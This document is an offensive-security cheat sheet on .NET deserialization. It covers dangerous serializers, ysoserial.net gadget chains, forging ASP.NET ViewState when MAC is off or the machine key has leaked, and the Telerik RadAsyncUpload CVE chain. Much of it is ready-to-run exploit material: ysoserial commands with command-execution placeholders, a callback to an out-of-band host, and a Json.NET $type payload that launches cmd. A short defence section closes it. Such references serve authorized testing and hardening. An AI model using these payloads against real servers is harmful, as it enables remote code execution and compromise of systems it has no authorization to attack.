# .NET Deserialization

.NET ships many serializers; several instantiate arbitrary types from attacker data.
ASP.NET **ViewState** is the single most common web sink. Legend: `‹…›` placeholder ·
`▸` technique · `⚑` gotcha · `★` high-signal. **RCE gadgets are lab/authorized.**

---

## The dangerous formatters

| Serializer | Dangerous when | Recognize |
|-----------|----------------|-----------|
| `BinaryFormatter` | always with untrusted input (type-permissive) | base64 **`AAEAAAD/////`** |
| `LosFormatter` | used for ViewState / state bags | base64, often `/wE…` |
| `ObjectStateFormatter` | ViewState persistence | as above |
| `SoapFormatter` | untrusted input | XML with CLR assembly type attrs |
| `NetDataContractSerializer` | emits CLR type names → arbitrary types | XML `z:Type`/assembly names |
| `DataContractSerializer`/`DataContractJsonSerializer` | with a type-permissive `KnownTypes`/resolver | XML/JSON with type hints |
| `JavaScriptSerializer` | with a `SimpleTypeResolver` (`__type`) | JSON `__type` key |
| `Json.NET` (Newtonsoft) | `TypeNameHandling` ≠ `None` | JSON **`$type`** key |
| `XmlSerializer` | type controlled by attacker (`xsi:type`) | XML |
| `fastJSON`, `FsPickler`, `Xaml`, `BinaryMessageFormatter` (MSMQ) | type-permissive | varies |

`BinaryFormatter`, `NetDataContractSerializer`, `SoapFormatter`, `LosFormatter`, and
`ObjectStateFormatter` are **inherently unsafe with untrusted input** (Microsoft now
marks `BinaryFormatter` obsolete/removed). Finding one of these fed by user data is the
whole bug.

---

## ysoserial.net — the gadget arsenal ★

```powershell
ysoserial.exe -g ‹Gadget› -f ‹Formatter› -o base64 -c "‹command›"
```

**▸ Gadgets** (what the chain abuses):
- `TypeConfuseDelegate` ★ — delegate type-confusion; works with `BinaryFormatter`,
  `LosFormatter`, `NetDataContractSerializer`, `ObjectStateFormatter` (the ViewState set).
- `ObjectDataProvider` ★ — WPF gadget that invokes an arbitrary method; the go-to for
  `Json.Net`, `Xaml`, `XmlSerializer`, `DataContractSerializer`, `FsPickler`.
- `WindowsIdentity` / `WindowsClaimsIdentity` — `DataContractJsonSerializer`/Json.Net.
- `DataSet` / `DataSetOldBehaviour`, `RolePrincipal`, `SessionSecurityToken`,
  `ClaimsPrincipal`, `TextFormattingRunProperties`, `ToolboxItemContainer`, `PSObject`
  (CVE-2017-8565), `ActivitySurrogateSelector` (needs compiling `ExploitClass.cs`).

**▸ Formatters** map to the gadget (`-f BinaryFormatter`, `-f LosFormatter`,
`-f Json.Net`, `-f ObjectStateFormatter`, `-f SoapFormatter`,
`-f DataContractSerializer`, `-f Xaml`, …). ⚑ Gadget↔formatter compatibility matters —
`ysoserial.exe -h` prints which gadgets each formatter supports.

```powershell
# BinaryFormatter cookie/param RCE (lab/authorized):
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "nslookup ‹ID›.oast.site"
# Json.NET TypeNameHandling sink:
ysoserial.exe -g ObjectDataProvider -f Json.Net -o raw -c "calc.exe"
```
See [pwntester/ysoserial.net](https://github.com/pwntester/ysoserial.net).

---

## ASP.NET ViewState ★ (the flagship web sink)

`__VIEWSTATE` is a `LosFormatter`/`ObjectStateFormatter` blob round-tripped through the
client. If you can forge it, you deserialize arbitrary objects server-side → RCE via
`TypeConfuseDelegate`. Whether you can depends on **MAC** and the **machineKey**.

**▸ Case 1 — MAC disabled (`enableViewStateMac=false`, or legacy/misconfig).** No
integrity check: forge freely.
```powershell
ysoserial.exe -g TypeConfuseDelegate -f ObjectStateFormatter -o base64 -c "‹cmd›"
# submit as __VIEWSTATE (also clear/duplicate __VIEWSTATEGENERATOR as needed)
```

**▸ Case 2 — MAC enabled but machineKey known/leaked.** ViewState is HMAC-signed with
`validationKey`+`validationAlg` (and maybe encrypted with `decryptionKey`). If the key
leaks (web.config disclosure, LFI, source leak, a **known default/hardcoded** key, or a
shared key across a farm), sign a valid payload:
```powershell
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "‹cmd›" \
  --generator=‹__VIEWSTATEGENERATOR› \
  --validationkey=‹HEXKEY› --validationalg=SHA1 \
  [--decryptionkey=‹HEX› --decryptionalg=AES]
```
⚑ `__VIEWSTATEGENERATOR` (a hidden field) feeds the MAC; grab it from the page.
⚑ **Default machine keys** shipped in some products/tutorials are catalogued — a
known-key check is worth running. ⚑ `viewgen` and `blacklist3r` help recover/verify keys.

**▸ Case 3 — unknown key, MAC on.** You cannot forge; pivot to leaking the key
(web.config via path traversal/LFI, backup files, `machineKey` in error pages).

⚑ **Success often looks like an error.** Because the gadget throws after executing, the
page frequently returns a `500`/ViewState error even on a *successful* RCE — verify with
an OOB callback, not the HTTP body. See
[HackTricks — ViewState](https://book.hacktricks.xyz/pentesting-web/deserialization/exploiting-__viewstate-parameter).

---

## Json.NET `TypeNameHandling` ★

Newtonsoft Json.NET is safe by default (`TypeNameHandling.None`). With
`TypeNameHandling.All`/`Objects`/`Auto` (or a permissive `SerializationBinder`), a
`$type` field instantiates attacker-chosen types → `ObjectDataProvider` RCE.
```json
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework",
 "MethodName":"Start","ObjectInstance":{"$type":"System.Diagnostics.Process, System",
 "StartInfo":{"$type":"System.Diagnostics.ProcessStartInfo, System",
 "FileName":"cmd","Arguments":"/c ‹cmd›"}}}
```
⚑ Grep the API for `TypeNameHandling`, `SimpleTypeResolver` (JavaScriptSerializer
`__type`), or a custom binder that doesn't restrict assemblies. Covered in Muñoz &
Mirosh, *Friday the 13th JSON Attacks*.

---

## Telerik UI for ASP.NET AJAX ★ (chained CVEs → RCE)

A widely exploited real-world chain:
- **CVE-2017-11317** — hardcoded default encryption key for `RadAsyncUpload`
  (`rauPostData`), letting you forge the upload configuration object.
- **CVE-2017-9248** — cryptographic weakness in `Telerik.Web.UI` dialog handler
  (`DialogParametersEncryptionKey`) enabling key recovery.
- **CVE-2019-18935** ★ — **insecure deserialization** in `RadAsyncUpload`: with the keys
  from the above, upload a `JavaScriptSerializer`-deserialized object that writes a DLL
  and loads it → RCE. ysoserial.net has a dedicated Telerik plugin.

⚑ Fingerprint via `Telerik.Web.UI.WebResource.axd`, `RadAsyncUpload` controls, and the
`Version` in resource URLs; then try default keys before anything noisy.

---

## DataContract / KnownTypes & defense

`DataContractSerializer`/`NetDataContractSerializer` are exploitable when the resolved
type set is attacker-influenced (permissive `DataContractResolver`, `NetDataContract`
emitting assembly-qualified names). **Defenses / bypass cues:**
- Prefer `DataContractSerializer` with a **fixed** known-type list, `XmlSerializer` with
  a fixed root type, or `System.Text.Json` (no polymorphic-by-type).
- A `SerializationBinder` is only as good as its allow-list — a broad or buggy binder is
  bypassable; look for `BindToType` that only checks the type name, not the assembly.
- `TypeNameHandling.None` / removing `BinaryFormatter` kills most of this — find the one
  endpoint that didn't get the memo.

## Key references

- [pwntester/ysoserial.net](https://github.com/pwntester/ysoserial.net)
- [Muñoz & Mirosh — Friday the 13th JSON Attacks](https://blackhat.com/docs/us-17/thursday/us-17-Munoz-Friday-The-13th-JSON-Attacks-wp.pdf)
- [HackTricks — ViewState](https://book.hacktricks.xyz/pentesting-web/deserialization/exploiting-__viewstate-parameter)
- [NVD — CVE-2019-18935 (Telerik)](https://nvd.nist.gov/vuln/detail/CVE-2019-18935)
